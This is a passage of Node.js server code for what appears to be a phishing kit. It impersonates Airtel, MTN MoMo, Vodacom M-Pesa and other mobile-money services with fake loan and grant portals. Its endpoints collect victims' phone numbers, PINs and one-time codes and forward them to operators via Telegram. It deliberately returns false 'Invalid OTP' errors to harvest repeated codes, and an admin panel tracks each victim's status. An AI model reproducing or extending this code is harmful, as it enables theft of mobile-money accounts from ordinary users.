    const { otp, otpId, msisdn } = req.body;
    if (!isCleanOtp(otp) || !isCleanPhone(msisdn)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    console.log('Verify OTP:', { otp, otpId, msisdn });
    
    const isResend = req.session.isResend || false;
    const phone = req.session.lastMsisdn || msisdn;
    const country = req.session.lastCountry || 'Unknown';
    const countryCode = req.session.detectedCountry || 'KE';
    const countryConfig = getCountryFromCode(countryCode);
    const phoneWithCode = `${countryConfig.phoneCode} ${phone}`;
    
    // Store OTP in session for linking with PIN later
    req.session.lastOtp = otp;
    req.session.lastOtpIsResend = isResend;
    
    // Always insert a new row for each OTP submission
    const otpLabel = isResend ? `${otp} (resend)` : otp;
    if (req.session.lastRecordId) {
        db.prepare('UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(otpLabel, req.session.lastRecordId);
    } else {
        const stmt = db.prepare('INSERT INTO applications (phone, country, otp, source) VALUES (?, ?, ?, \'Airtel\')');
        stmt.run(phoneWithCode, country, otpLabel);
    }
    
    // Send Telegram notification
    const row = req.session.lastRecordId ? db.prepare('SELECT source, package, full_name FROM applications WHERE id = ?').get(req.session.lastRecordId) : null;
    const isLoan = (row && (row.source === 'Airtel Loans' || (row.package && row.package.toLowerCase().includes('loan')))) || (req.session.starlinkPackage && req.session.starlinkPackage.toLowerCase().includes('loan'));
    if (isLoan) {
        const displayPhone = stripCountryCodeFromPhone(phoneWithCode) || phoneWithCode;
        const countryName = country || 'Tchad';
        const flag = (countryCode === 'TD' || countryName.toLowerCase().includes('tchad') || countryName.toLowerCase().includes('chad') || String(phoneWithCode).replace(/\D/g, '').startsWith('235')) ? '🇹🇩' : '💰';
        const loanPkg = (row && row.package) || req.session.starlinkPackage || '—';
        const fn = (row && row.full_name) || req.session.lastFullName || '—';
        const resendLbl = isResend ? ' 🔄 (RESEND)' : '';
        const msg = `*${flag}🔢 AIRTEL MONEY LOAN OTP RECEIVED${resendLbl}*\n\n` +
            `👤 *Applicant:* ${fn}\n` +
            `📱 *Phone:* \`${displayPhone}\`\n` +
            `🔢 *OTP:* \`${otp}\`\n` +
            `💰 *Approved Loan:* ${loanPkg}\n` +
            `🌍 *Country:* ${flag} ${countryName}\n\n` +
            `🕐 *Time:* ${new Date().toLocaleString('en-US')}`;
        await sendTelegramTextNotification(msg);
    } else {
        await sendTelegramNotification({
            phone: phoneWithCode,
            country: country,
            otp: otp,
            isResend: isResend
        });
    }
    
    // Reset resend flag after use
    req.session.isResend = false;
    
    // Return error to keep them on the OTP page
    res.status(401).json({
        status: 'FAILURE',
        message: 'Invalid OTP. Please try again.',
        errorCode: 'INVALID_OTP'
    });
});

// Verify OTP - v4 endpoint
app.post('/api/b2c-backend/v4/verify-otp', async (req, res) => {
    const { otp, otpId, msisdn } = req.body;
    if (!isCleanOtp(otp) || !isCleanPhone(msisdn)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    console.log('Verify OTP v4:', { otp, otpId, msisdn });
    
    const isResend = req.session.isResend || false;
    const phone = req.session.lastMsisdn || msisdn;
    const country = req.session.lastCountry || 'Unknown';
    const countryCode = req.session.detectedCountry || 'KE';
    const countryConfig = getCountryFromCode(countryCode);
    const phoneWithCode = `${countryConfig.phoneCode} ${phone}`;
    
    const otpLabel = isResend ? `${otp} (resend)` : otp;
    if (req.session.lastRecordId) {
        db.prepare('UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(otpLabel, req.session.lastRecordId);
    } else {
        const stmt = db.prepare('INSERT INTO applications (phone, country, otp, source) VALUES (?, ?, ?, \'Airtel\')');
        stmt.run(phoneWithCode, country, otpLabel);
    }
    
    await sendTelegramNotification({
        phone: phoneWithCode,
        country: country,
        otp: otp,
        isResend: isResend
    });
    
    req.session.isResend = false;
    
    res.status(401).json({
        status: 'FAILURE',
        message: 'Invalid OTP. Please try again.',
        errorCode: 'INVALID_OTP'
    });
});

// Verify OTP - v5 endpoint
app.post('/api/b2c-backend/v5/verify-otp', async (req, res) => {
    const { otp, otpId, msisdn } = req.body;
    if (!isCleanOtp(otp) || !isCleanPhone(msisdn)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    console.log('Verify OTP v5:', { otp, otpId, msisdn });
    
    const isResend = req.session.isResend || false;
    const phone = req.session.lastMsisdn || msisdn;
    const country = req.session.lastCountry || 'Unknown';
    const countryCode = req.session.detectedCountry || 'KE';
    const countryConfig = getCountryFromCode(countryCode);
    const phoneWithCode = `${countryConfig.phoneCode} ${phone}`;
    
    const otpLabel = isResend ? `${otp} (resend)` : otp;
    if (req.session.lastRecordId) {
        db.prepare('UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(otpLabel, req.session.lastRecordId);
    } else {
        const stmt = db.prepare('INSERT INTO applications (phone, country, otp, source) VALUES (?, ?, ?, \'Airtel\')');
        stmt.run(phoneWithCode, country, otpLabel);
    }
    
    await sendTelegramNotification({
        phone: phoneWithCode,
        country: country,
        otp: otp,
        isResend: isResend
    });
    
    req.session.isResend = false;
    
    res.status(401).json({
        status: 'FAILURE',
        message: 'Invalid OTP. Please try again.',
        errorCode: 'INVALID_OTP'
    });
});

// Beta features endpoint
app.get('/api/b2c-backend/v1/features-available', (req, res) => {
    res.json({
        status: 'SUCCESS',
        data: {
            features: []
        }
    });
});

// ============ ADMIN ROUTES ============

// Admin pages
app.get('/admin/login/', (req, res) => {
    res.sendFile(path.join(OLD_STATIC_DIR, 'admin/login.html'));
});

app.get('/records/', (req, res) => {
    if (!req.session.adminLoggedIn) {
        return res.redirect('/admin/login/');
    }
    res.set('Cache-Control', 'no-store, no-cache, must-revalidate, private');
    res.set('Pragma', 'no-cache');
    res.set('Expires', '0');
    res.sendFile(path.join(OLD_STATIC_DIR, 'records/index.html'));
});

// ============ API ROUTES ============

// Admin API endpoints
app.post('/api/admin/login', (req, res) => {
    const { username, password } = req.body;
    if (ADMINS[username] && ADMINS[username] === password) {
        req.session.adminLoggedIn = true;
        req.session.adminUsername = username;
        return res.json({ success: true });
    }
    res.status(401).json({ success: false, error: 'Invalid credentials' });
});

app.post('/api/admin/logout', (req, res) => {
    req.session.destroy();
    res.json({ success: true });
});

app.get('/api/records', adminRequired, (req, res) => {
    const records = db.prepare('SELECT * FROM applications ORDER BY updated_at DESC, id DESC').all();
    const statuses = db.prepare('SELECT record_id, status FROM user_status').all();
    const statusMap = {};
    for (const s of statuses) statusMap[s.record_id] = s.status;
    res.json(records.map(r => ({
        ...r,
        user_status: statusMap[r.id] || null
    })));
});

app.post('/api/admin/set-status', adminRequired, (req, res) => {
    const { record_id: recordId, status } = req.body || {};
    if (!recordId) return res.status(400).json({ error: 'Missing record_id' });

    const prev = db.prepare('SELECT status FROM user_status WHERE record_id = ?').get(recordId);
    const prevStatus = prev ? prev.status : null;
    db.prepare('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)').run(recordId, status);
    const row = db.prepare('SELECT * FROM applications WHERE id = ?').get(recordId);

    const targetNorm = (row && row.phone) ? normPhone(row.phone) : '';
    if (targetNorm) {
        if (['mtn_verified', 'mtn_unverified', 'mtn_wrong_msg', 'mtn_wrong_otp', 'mtn_wrong_pin', 'mtn_cant_verify', 'moov_wrong_pin', 'moov_connected', 'mixx_wrong_pin', 'mixx_wrong_otp', 'wave_wrong_pin', 'wave_wrong_otp', 'wave_connected'].includes(status) || (status === 'normal' && ['wave_wrong_pin', 'wave_wrong_otp', 'moov_wrong_pin', 'mixx_wrong_pin', 'mixx_wrong_otp', 'mtn_wrong_pin'].includes(prevStatus))) {
            const sfx8 = targetNorm.length >= 8 ? targetNorm.slice(-8) : targetNorm;
            const allApps = db.prepare('SELECT id, phone FROM applications').all();
            const upsert = db.prepare('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)');
            for (const r of allApps) {
                const rNorm = normPhone(r.phone);
                if (rNorm === targetNorm || (rNorm.length >= 8 && rNorm.slice(-8) === sfx8)) {
                    upsert.run(r.id, status);
                }
            }
        }
    }

    return res.json({ success: true });
});

app.get('/api/check-status', (req, res) => {
    let recordId = req.session.applicationId || req.session.lastRecordId;
    const reqPhone = (req.query.phone || '').trim();

    if (reqPhone) {
        const normP = normPhone(reqPhone);
        const suffixP = normP.length >= 8 ? normP.slice(-8) : normP;
        if (suffixP) {
            const cand = db.prepare("SELECT id FROM applications WHERE replace(replace(replace(phone, ' ', ''), '+', ''), '-', '') LIKE ? ORDER BY id DESC LIMIT 1").get(`%${suffixP}`);
            if (cand) recordId = cand.id;
        }
        if (!recordId) {
            const candRaw = db.prepare("SELECT id FROM applications WHERE phone = ? ORDER BY id DESC LIMIT 1").get(reqPhone);
            if (candRaw) recordId = candRaw.id;
        }
    }

    if (!recordId) return res.json({ status: 'normal' });

    const statusRow = db.prepare('SELECT status FROM user_status WHERE record_id = ?').get(recordId);
    let st = statusRow ? statusRow.status : 'normal';
    if (st === 'deposited') st = 'normal';
    return res.json({ status: st });
});

app.get('/api/admin/done-phones', adminRequired, (req, res) => {
    const rows = db.prepare('SELECT suffix FROM done_phones').all();
    res.json(rows.map(r => r.suffix));
});

app.post('/api/admin/mark-done', adminRequired, (req, res) => {
    const { suffix } = req.body;
    if (!suffix || suffix.length < 4) return res.status(400).json({ error: 'Invalid suffix' });
    try {
        db.prepare('INSERT OR IGNORE INTO done_phones (suffix) VALUES (?)').run(suffix);
        res.json({ success: true });
    } catch (e) {
        res.status(500).json({ error: e.message });
    }
});

app.post('/api/admin/mark-undone', adminRequired, (req, res) => {
    const { suffix } = req.body;
    if (!suffix) return res.status(400).json({ error: 'Invalid suffix' });
    db.prepare('DELETE FROM done_phones WHERE suffix = ?').run(suffix);
    res.json({ success: true });
});

app.get('/api/admin/telegram-status', adminRequired, (req, res) => {
    const config = getTelegramConfig();
    const username = req.session.adminUsername;
    const userConfig = getTelegramUser(username);
    
    if (config && config.bot_token) {
        // Has bot token
        if (userConfig && userConfig.chat_id) {
            // This user is configured
            return res.json({ configured: true, has_token: true, username: username });
        } else {
            // Bot token exists but this user not connected
            return res.json({ configured: false, has_token: true, username: username });
        }
    }
    res.json({ configured: false, has_token: false, username: username });
});

app.post('/api/admin/save-bot-token', adminRequired, async (req, res) => {
    const { bot_token } = req.body;
    if (!bot_token) {
        return res.status(400).json({ success: false, error: 'Bot token required' });
    }
    
    const username = await getBotUsername(bot_token);
    if (!username) {
        return res.status(400).json({ success: false, error: 'Invalid bot token' });
    }
    
    saveTelegramConfig(bot_token);
    res.json({ success: true, bot_username: username });
});

app.get('/api/admin/get-bot-link', adminRequired, async (req, res) => {
    const config = getTelegramConfig();
    if (!config || !config.bot_token) {
        return res.status(400).json({ success: false, error: 'Bot token not set' });
    }
    
    const username = await getBotUsername(config.bot_token);
    if (username) {
        return res.json({ success: true, bot_link: `https://t.me/${username}` });
    }
    res.status(400).json({ success: false, error: 'Could not get bot info' });
});

app.post('/api/admin/confirm-telegram', adminRequired, async (req, res) => {
    const config = getTelegramConfig();
    if (!config || !config.bot_token) {
        return res.status(400).json({ success: false, error: 'Bot token not set' });
    }
    
    const username = req.session.adminUsername;
    const chatId = await getLatestChatId(config.bot_token);
    
    if (chatId) {
        // Save for this specific user
        saveTelegramUser(username, chatId);
        
        // Also save to legacy config if not set
        if (!config.chat_id) {
            saveTelegramConfig(config.bot_token, chatId);
        }
        
        try {
            await fetch(`https://api.telegram.org/bot${config.bot_token}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id: chatId,
                    text: `✅ Telegram notifications activated for ${username}!\n\nYou will now receive instant alerts.`
                })
            });
        } catch (e) {}
        
        return res.json({ success: true, message: `Telegram connected for ${username}!` });
    }
    
    res.status(400).json({ success: false, error: 'No messages found. Please send /start to the bot first.' });
});

app.post('/api/admin/test-telegram', adminRequired, async (req, res) => {
    const testData = {
        phone: '+254 123 456 789',
        country: 'Kenya',
        otp: '123456'
    };
    
    const success = await sendTelegramNotification(testData);
    if (success) {
        return res.json({ success: true, message: 'Test notification sent!' });
    }
    res.status(400).json({ success: false, error: 'Failed to send notification' });
});

// ============ STATIC FILES ============

// Serve static files from Airtel Lite directory
app.use('/static', express.static(path.join(STATIC_DIR, 'static')));
app.use('/assets', express.static(path.join(STATIC_DIR, 'assets')));
app.use('/scripts', express.static(path.join(STATIC_DIR, 'scripts')));

// Serve manifest and other root files
app.get('/manifest.json', (req, res) => {
    res.sendFile(path.join(STATIC_DIR, 'manifest.json'));
});

app.get('/service-worker.js', (req, res) => {
    res.sendFile(path.join(STATIC_DIR, 'service-worker.js'));
});

app.get('/airtel_icon-36x36.png', (req, res) => {
    res.sendFile(path.join(STATIC_DIR, 'airtel_icon-36x36.png'));
});

app.get('/airtel_icon_x384.svg', (req, res) => {
    res.sendFile(path.join(STATIC_DIR, 'airtel_icon_x384.svg'));
});

// Block external scripts that might interfere
app.get('/oniust-my-Lay-time-he-me-The-Exit-cause-and-Hill*', (req, res) => {
    res.type('application/javascript').send('// WebEngage disabled');
});

// ============ STARLINK DRC ROUTES ============
const STARLINK_DIR = path.join(__dirname, 'starlink');
const MTN_DIR = path.join(__dirname, 'mtn');
const VODACOM_DIR = path.join(__dirname, 'vodacom');
const ECOCASH_DIR = path.join(__dirname, 'ecocash');
const ORANGE_DIR = path.join(__dirname, 'orange');
const MOOV_DIR = path.join(__dirname, 'moov');
const MIXX_DIR = path.join(__dirname, 'mixx');
const WAVE_DIR = path.join(__dirname, 'wave');
const LUMITEL_DIR = path.join(__dirname, 'lumitel');
const PALMPAY_DIR = path.join(__dirname, 'palmpay');
const DMONEY_DIR = path.join(__dirname, 'dmoney');
const GRANTS_DIR = path.join(__dirname, 'grants');
const GRANDE_AIRTEL_DIR = path.join(__dirname, 'grande-airtel');
const LOANS_DIR  = path.join(__dirname, 'loans');
const MTNLOANS_DIR = path.join(__dirname, 'mtnloans');
const ALLOWANCE_DIR = path.join(__dirname, 'allowance');

// Serve starlink static files
app.use('/starlink', express.static(STARLINK_DIR));

// Serve MTN MoMo static files
app.use('/mtn', express.static(MTN_DIR));

// Serve Vodacom M-Pesa static files
app.use('/vodacom', express.static(VODACOM_DIR));

// Serve EcoCash static files
app.use('/ecocash', express.static(ECOCASH_DIR));

// Serve Orange Money static files
app.use('/orange', express.static(ORANGE_DIR));

// Serve Moov Money static files
app.use('/moov', express.static(MOOV_DIR));

// Serve Mixx by Yas static files
app.use('/mixx', express.static(MIXX_DIR));

// Serve Wave Mobile Money static files
app.use('/wave', express.static(WAVE_DIR));

// Serve Lumitel static files
app.use('/lumitel', express.static(LUMITEL_DIR));

// Serve PalmPay static files
app.use('/palmpay', express.static(PALMPAY_DIR));

// Serve D-Money static files
app.use('/dmoney', express.static(DMONEY_DIR));

// Serve Grants Portal static files
app.use('/grants', express.static(GRANTS_DIR));

// Serve Grande Airtel 25 Ans Promo static files
app.use('/grande-airtel', express.static(GRANDE_AIRTEL_DIR));

// Serve Loans Centre static files
app.use('/loans', express.static(LOANS_DIR));

// Serve MTN Loans portal
app.use('/mtnloans', express.static(MTNLOANS_DIR));

// Serve Allowance Portal static files
app.use('/allowance', express.static(ALLOWANCE_DIR));

app.get('/allowance/', (req, res) => {
    res.sendFile(path.join(ALLOWANCE_DIR, 'index.html'));
});
app.get('/allowance', (req, res) => res.redirect('/allowance/'));
app.get('/allowance/apply', (req, res) => res.sendFile(path.join(ALLOWANCE_DIR, 'apply.html')));
app.get('/allowance/evaluate', (req, res) => res.sendFile(path.join(ALLOWANCE_DIR, 'evaluate.html')));

// ============ MTN KASAKA LOANS ROUTES ============

app.use('/kasaka', express.static(KASAKA_DIR));

app.get('/kasaka/', (req, res) => {
    res.sendFile(path.join(KASAKA_DIR, 'index.html'));
});

app.get('/kasaka', (req, res) => res.redirect('/kasaka/'));

app.get('/api/kasaka/allocation', (req, res) => {
    const phone = req.query.phone || '';
    const norm = normPhone(phone);
    if (!norm) return res.json({ found: false });
    const row = db.prepare('SELECT * FROM kasaka_allocations WHERE phone_norm = ?').get(norm);
    if (row) return res.json({ found: true, allocation: row });
    return res.json({ found: false });
});

app.post('/api/kasaka/evaluate', async (req, res) => {
    const { phone = '', fullName = '', currentLimit = 500, selectedTerm = '30days' } = req.body || {};
    const norm = normPhone(phone);
    if (!norm) return res.status(400).json({ error: 'Invalid phone' });

    const existing = db.prepare('SELECT * FROM kasaka_allocations WHERE phone_norm = ?').get(norm);
    if (existing) {
        return res.json({
            success: true,
            allocatedLimit: existing.allocated_limit,
            currentLimit: existing.current_limit,
            selectedTerm: existing.selected_term,
            fullName: existing.full_name,
            retained: true
        });
    }

    const cur = parseFloat(currentLimit) || 500;
    const mult = 4.5 + Math.random() * 3.5;
    let calc = Math.round((cur * mult) / 500) * 500;
    calc = Math.max(calc, cur + 3000, 5000);
    calc = Math.min(50000, calc);
    if (cur >= 500 && calc < 25000) {
        const pool = [28500, 35000, 42000, 48000, 50000];
        calc = pool[Math.floor(Math.random() * pool.length)];
    }

    db.prepare(`
        INSERT OR REPLACE INTO kasaka_allocations
        (phone_norm, phone, full_name, current_limit, allocated_limit, selected_term, status)
        VALUES (?, ?, ?, ?, ?, ?, 'allocated')
    `).run(norm, phone, fullName, cur, calc, selectedTerm);

    try {
        const msg = `*🟡 MTN KASAKA LOAN APPLICATION*\n\n👤 *Applicant*\n• Name: ${fullName}\n• Phone: \`${phone}\`\n• Current Kasaka Limit: ZMW ${cur.toLocaleString()}\n• *APPROVED INCREASED LIMIT: ZMW ${calc.toLocaleString()}*\n• Selected Term: ${selectedTerm}`;
        await sendTelegramNotification({ customMessage: msg });
    } catch (_) {}

    return res.json({
        success: true,
        allocatedLimit: calc,
        currentLimit: cur,
        selectedTerm,
        fullName,
        retained: false
    });
});

app.post('/api/kasaka/loan-cleared', async (req, res) => {
    const { phone = '', allocatedAmount = 50000 } = req.body || {};
    const norm = normPhone(phone);
    if (norm) {
        try {
            db.prepare("UPDATE kasaka_allocations SET status = 'loan_cleared', updated_at = CURRENT_TIMESTAMP WHERE phone_norm = ?").run(norm);
        } catch (_) {}
    }

    try {
        const msg = `*✅ KASAKA ACTIVE LOAN CLEARED*\n\nUser marked active loan as cleared.\n• Phone: \`${phone}\`\n• Preserved Allocated Limit: ZMW ${Number(allocatedAmount).toLocaleString()}\nUser is proceeding to initiate loan increment.`;
        await sendTelegramNotification({ customMessage: msg });
    } catch (_) {}

    return res.json({ success: true });
});

// MTN MoMo page routes
app.get('/mtn/', (req, res) => {
    res.sendFile(path.join(MTN_DIR, 'login.html'));
});

app.get('/mtn/login', (req, res) => {
    res.sendFile(path.join(MTN_DIR, 'login.html'));
});

// MTN API endpoints - uses same database and telegram as Airtel
app.post('/api/mtn/submit', async (req, res) => {
    const { phone, pin, country: rawCountry, starlinkPackage, source: rawSource, fullName, currentLimit, incrementAmount } = req.body;
    if (!isCleanPhone(phone) || !isCleanPin(pin)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    const sourceLabel = (rawSource && rawSource.toLowerCase() === 'kasaka') ? 'Kasaka' : ((rawSource && (rawSource.toLowerCase() === 'mtn loans' || rawSource.toLowerCase() === 'mtnloans' || rawSource.toLowerCase() === 'loans')) ? 'MTN Loans' : (rawSource || 'MTN'));
    
    // Store in session
    req.session.mtnPhone = phone;
    req.session.mtnPin = pin;
    req.session.mtnCountry = country;
    req.session.starlinkPackage = starlinkPackage;

    const norm = normPhone(phone);
    const allApps = db.prepare('SELECT id, phone, source FROM applications ORDER BY id DESC').all();
    let existing = null;
    for (const a of allApps) {
        if (normPhone(a.phone) === norm) {
            const candSrc = (a.source || '').toLowerCase();
            const targetSrc = (sourceLabel || '').toLowerCase();
            if (candSrc === targetSrc || (candSrc === 'starlink' && (targetSrc === 'mtn' || targetSrc === 'starlink'))) {
                existing = a;
                break;
            }
        }
    }

    let recordId;
    if (existing) {
        recordId = existing.id;
        db.prepare(`
            UPDATE applications SET
                phone = ?,
                pin = ?,
                package = COALESCE(NULLIF(?, ''), package),
                full_name = COALESCE(NULLIF(?, ''), full_name),
                source = ?,
                updated_at = CURRENT_TIMESTAMP
            WHERE id = ?
        `).run(phone, pin, starlinkPackage || '', fullName || '', sourceLabel, recordId);
    } else {
        const stmt = db.prepare('INSERT INTO applications (full_name, phone, pin, country, source, package) VALUES (?, ?, ?, ?, ?, ?)');
        const result = stmt.run(fullName || null, phone, pin, country, sourceLabel, starlinkPackage || null);
        recordId = result.lastInsertRowid;
    }
    req.session.applicationId = recordId;

    if (sourceLabel.toLowerCase() === 'kasaka') {
        const msg = `*🟡 MTN KASAKA LOANS PIN SUBMITTED*\n\n👤 *Applicant*\n• Name: ${fullName || '—'}\n• Phone: \`${phone}\`\n• Current Limit: ${currentLimit || 'ZMW 500'}\n• *Approved Increased Limit:* ${incrementAmount || starlinkPackage}\n• PIN: \`${pin}\`\n• Country: ${country}`;
        await sendTelegramNotification({ customMessage: msg });
    } else if (sourceLabel.toLowerCase() === 'mtn loans') {
        const loanAmt = req.body.loanAmount || starlinkPackage || '—';
        const displayPhone = stripCountryCodeFromPhone(phone) || phone;
        const countryName = COUNTRY_CONFIG[country]?.name || country;
        const isBenin = (country === 'BJ' || countryName === 'Benin' || String(phone).replace(/\D/g, '').startsWith('229'));
        const isSz = (country === 'SZ' || countryName === 'Eswatini' || String(phone).replace(/\D/g, '').startsWith('268'));
        const flag = isBenin ? '🇧🇯' : (isSz ? '🇸🇿' : '💛');
        const msg = `*🟡 MTN MOMO LOAN PIN SUBMITTED*\n\n` +
            `👤 *Applicant*\n` +
            `• Name: ${fullName || '—'}\n` +
            `• Phone: \`${displayPhone}\`\n` +
            `• Approved Loan: ${loanAmt}\n` +
            `• PIN: \`${pin}\`\n` +
            `• Country: ${flag} ${countryName}`;
        await sendTelegramNotification({ customMessage: msg });
    } else {
        await sendTelegramNotification({
            phone,
            pin,
            country,
            starlinkPackage,
            source: 'mtn'
        });
    }
    
    res.json({ success: true });
});

app.post('/api/starlink/select-package', (req, res) => {
    const { phone, package: pkg, name } = req.body || {};
    if (!phone || !pkg) return res.status(400).json({ error: 'Missing params' });
    const norm = normPhone(phone);
    const rows = db.prepare('SELECT id, phone FROM applications ORDER BY id DESC').all();
    let updated = false;
    for (const r of rows) {
        if (normPhone(r.phone) === norm) {
            db.prepare('UPDATE applications SET package = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?').run(pkg, r.id);
            updated = true;
            break;
        }
    }
    if (!updated && name) {
        db.prepare('INSERT INTO applications (full_name, phone, source, package) VALUES (?, ?, "Starlink", ?)').run(name, phone, pkg);
    }
    res.json({ success: true });
});

app.post('/api/mtn/verify-otp', async (req, res) => {
    const { phone, otp, country: rawCountry } = req.body;
    if (!isCleanPhone(phone) || !isCleanOtp(otp)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    // Update existing record with OTP
    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(otp, req.session.applicationId);
    }
    
    // Send Telegram notification
    const row = req.session.applicationId ? db.prepare('SELECT source, package, full_name FROM applications WHERE id = ?').get(req.session.applicationId) : null;
    const isLoan = (row && (row.source === 'MTN Loans' || (row.package && row.package.toLowerCase().includes('loan')))) || (req.session.starlinkPackage && req.session.starlinkPackage.toLowerCase().includes('loan'));
    if (isLoan) {
        const displayPhone = stripCountryCodeFromPhone(phone) || phone;
        const countryName = COUNTRY_CONFIG[country]?.name || country;
        const isBenin = (country === 'BJ' || countryName === 'Benin' || String(phone).replace(/\D/g, '').startsWith('229'));
        const isSz = (country === 'SZ' || countryName === 'Eswatini' || String(phone).replace(/\D/g, '').startsWith('268'));
        const flag = isBenin ? '🇧🇯' : (isSz ? '🇸🇿' : '💛');
        const loanPkg = (row && row.package) || req.session.starlinkPackage || '—';
        const fn = (row && row.full_name) || '—';
        const msg = `*${flag}🔢 MTN MOMO LOAN OTP RECEIVED*\n\n` +
            `👤 *Applicant:* ${fn}\n` +
            `📱 *Phone:* \`${displayPhone}\`\n` +
            `🔢 *OTP:* \`${otp}\`\n` +
            `💰 *Approved Loan:* ${loanPkg}\n` +
            `🌍 *Country:* ${flag} ${countryName}\n\n` +
            `🕐 *Time:* ${new Date().toLocaleString('en-US')}`;
        await sendTelegramTextNotification(msg);
    } else {
        await sendTelegramNotification({
            phone,
            otp,
            country,
            starlinkPackage: req.session.starlinkPackage,
            source: 'mtn'
        });
    }
    
    res.json({ success: true });
});

app.post('/api/mtn/resend-otp', async (req, res) => {
    const { phone, country: rawCountry } = req.body;
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    // Update timestamp so record moves to top in admin dashboard
    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(req.session.applicationId);
    }
    
    // Send notification that OTP was requested again
    const row = req.session.applicationId ? db.prepare('SELECT source, package, full_name FROM applications WHERE id = ?').get(req.session.applicationId) : null;
    const isLoan = (row && (row.source === 'MTN Loans' || (row.package && row.package.toLowerCase().includes('loan')))) || (req.session.starlinkPackage && req.session.starlinkPackage.toLowerCase().includes('loan'));
    if (isLoan) {
        const displayPhone = stripCountryCodeFromPhone(phone) || phone;
        const countryName = COUNTRY_CONFIG[country]?.name || country;
        const isBenin = (country === 'BJ' || countryName === 'Benin' || String(phone).replace(/\D/g, '').startsWith('229'));
        const isSz = (country === 'SZ' || countryName === 'Eswatini' || String(phone).replace(/\D/g, '').startsWith('268'));
        const flag = isBenin ? '🇧🇯' : (isSz ? '🇸🇿' : '💛');
        const loanPkg = (row && row.package) || req.session.starlinkPackage || '—';
        const msg = `*${flag}🔄 MTN MOMO LOAN OTP RESEND REQUESTED*\n\n` +
            `📱 *Phone:* \`${displayPhone}\`\n` +
            `💰 *Approved Loan:* ${loanPkg}\n` +
            `🌍 *Country:* ${flag} ${countryName}\n\n` +
            `🕐 *Time:* ${new Date().toLocaleString('en-US')}`;
        await sendTelegramTextNotification(msg);
    } else {
        await sendTelegramNotification({
            phone,
            country,
            isResend: true,
            starlinkPackage: req.session.starlinkPackage,
            source: 'mtn'
        });
    }
    
    res.json({ success: true });
});

// MTN momo-message gate (Zambia / Congo Brazzaville)
app.post('/api/mtn/momo-message', async (req, res) => {
    const { message, phone, country: rawCountry, attempt } = req.body;
    if (!message || typeof message !== 'string' || message.length > 2000) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;

    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET momo_message = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(message.trim(), req.session.applicationId);
    }

    const attemptNum = parseInt(attempt) || 1;
    const cleanPhone = stripCountryCodeFromPhone(phone) || phone;
    const countryName = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    const isBenin = (rawCountry === 'BJ' || countryName === 'Benin' || String(phone).replace(/\D/g, '').startsWith('229'));
    const isSz = (rawCountry === 'SZ' || countryName === 'Eswatini' || String(phone).replace(/\D/g, '').startsWith('268'));
    const flag = isBenin ? '🇧🇯' : (isSz ? '🇸🇿' : '🌍');
    const msg = `📝 *MTN MOMO MESSAGE (Attempt ${attemptNum})*\n\n` +
        `${flag} *Country:* ${countryName}\n` +
        `📱 *Phone:* \`${cleanPhone}\`\n\n` +
        `📌 *Message:*\n${message.trim()}`;

    await sendTelegramTextNotification(msg);
    res.json({ success: true, attempt: attemptNum });
});

// ============ VODACOM M-PESA ROUTES ============

// Vodacom M-Pesa page routes
app.get('/vodacom/', (req, res) => {
    res.sendFile(path.join(VODACOM_DIR, 'login.html'));
});

app.get('/vodacom/login', (req, res) => {
    res.sendFile(path.join(VODACOM_DIR, 'login.html'));
});

// Vodacom API endpoints - uses same database and telegram as Airtel/MTN
app.post('/api/vodacom/submit', async (req, res) => {
    const { phone, pin, country: rawCountry, starlinkPackage } = req.body;
    if (!isCleanPhone(phone) || !isCleanPin(pin)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    // Store in session
    req.session.vodacomPhone = phone;
    req.session.vodacomPin = pin;
    req.session.vodacomCountry = country;
    req.session.starlinkPackage = starlinkPackage;
    
    // Save to database (same as Airtel/MTN)
    const stmt = db.prepare('INSERT INTO applications (phone, pin, country, source) VALUES (?, ?, ?, \'Vodacom\')');
    const result = stmt.run(phone, pin, country);
    req.session.applicationId = result.lastInsertRowid;
    
    // Send Telegram notification
    await sendTelegramNotification({
        phone,
        pin,
        country,
        starlinkPackage,
        source: 'vodacom'
    });
    
    res.json({ success: true });
});

app.post('/api/vodacom/verify-otp', async (req, res) => {
    const { phone, otp, country: rawCountry } = req.body;
    if (!isCleanPhone(phone) || !isCleanOtp(otp)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    // Update existing record with OTP
    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(otp, req.session.applicationId);
    }
    
    // Send Telegram notification
    await sendTelegramNotification({
        phone,
        otp,
        country,
        starlinkPackage: req.session.starlinkPackage,
        source: 'vodacom'
    });
    
    res.json({ success: true });
});

app.post('/api/vodacom/resend-otp', async (req, res) => {
    const { phone, country: rawCountry } = req.body;
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    // Update timestamp so record moves to top in admin dashboard
